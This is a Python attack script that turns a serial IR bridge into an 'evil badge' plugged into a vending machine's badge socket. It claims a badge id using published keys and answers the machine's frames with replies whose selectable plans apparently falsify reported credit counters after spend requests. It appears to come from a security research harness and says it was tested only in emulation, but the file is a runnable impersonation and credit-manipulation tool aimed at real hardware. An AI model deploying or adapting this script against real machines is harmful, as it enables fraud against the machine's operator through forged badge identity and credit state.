#!/usr/bin/env python3
"""evil_socket: run proto.evil.EvilBadge on a HackIR bridge placed in a vending machine's badge socket.

NOT RUN AGAINST HARDWARE BY ITS AUTHOR. Logic tested against the real Vendo_server.pl in emulation only
(harness/attacks.py E11). It transmits only in reply to frames from id 0x02FF, and only with --transmit.

    evil_socket.py --port /dev/cu.usbserial-XXXX --id 0x01b5 --transmit [--plan 0]

Keys: the id you claim must have a key the machine knows; by default it is looked up in the published key
file. While running, press Enter to step to the next plan (see proto/evil.py) before re-inserting.
The machine also needs its "badge present" switch closed; that is mechanical and not this script's job.
"""
import argparse
import os
import select
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.dirname(HERE))
sys.path.insert(0, HERE)

from proto import frame  # noqa: E402
from proto.evil import PLANS, EvilBadge  # noqa: E402
from transport import SerialTransport, open_bridge  # noqa: E402
import badgectl  # noqa: E402


def serve(tr, evil, seconds=None, stdin=None, out=print):
    """Answer the vending machine until interrupted. Returns the number of frames answered."""
    answered = 0
    end = time.time() + seconds if seconds else None
    while end is None or time.time() < end:
        frames, _ = tr.read(0.05)
        for f in frames:
            if f.badge_id != frame.VENDO_ID:
                continue                     # our own echo, or some other badge
            for reply in evil.on_ir(f.encode()):
                time.sleep(0.025)            # a real badge waits about 25 ms before replying
                tr.send(reply)
                answered += 1
            if f.type == frame.T_SPEND and evil.requests:
                out("spend request for %d credits confirmed (plan %s); now reporting seen=%d spent=%d" % (
                    evil.requests[-1][0], PLANS[evil.plan], evil.seen, evil.spent))
            elif f.type == frame.T_DUMP_REQ:
                out("dump sent: seen=%d spent=%d once=%04x" % (evil.seen, evil.spent, evil.once))
        if stdin is not None and select.select([stdin], [], [], 0)[0]:
            stdin.readline()
            out("plan -> %s" % evil.next_plan())
        if seconds is None and not frames:
            continue
        if seconds is not None and not frames and getattr(tr, "_pending", None) == []:
            break
    return answered


def main(argv=None):
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--port", required=True, help="tigard, c9 or a device path")
    ap.add_argument("--baud", type=int, default=4800)
    ap.add_argument("--id", type=lambda x: int(x, 0), required=True, help="badge id to claim")
    ap.add_argument("--key", help="20 hex digits; default: published key file entry for --id")
    ap.add_argument("--keyfile", default=badgectl.DEFAULT_KEYFILE)
    ap.add_argument("--plan", type=int, default=0, help="0 plain, 1 red-65536, 2 wrap")
    ap.add_argument("--transmit", action="store_true")
    a = ap.parse_args(argv)
    if not a.transmit:
        raise SystemExit("this script only makes sense transmitting; re-run with --transmit once you have read the docstring")
    key = bytes.fromhex(a.key) if a.key else badgectl.load_keys(a.keyfile).get(a.id)
    if not key:
        raise SystemExit("no key for id 0x%04x (a machine running the published server would crash on this id)" % a.id)
    evil = EvilBadge(a.id, key, plan=a.plan)
    tr = SerialTransport(open_bridge(a.port), a.baud, transmit=True)
    print("evil badge 0x%04x, plan %s. Enter = next plan, Ctrl-C = quit." % (a.id, PLANS[evil.plan]))
    try:
        serve(tr, evil, stdin=sys.stdin)
    except KeyboardInterrupt:
        pass
    finally:
        tr.close()


if __name__ == "__main__":
    main()
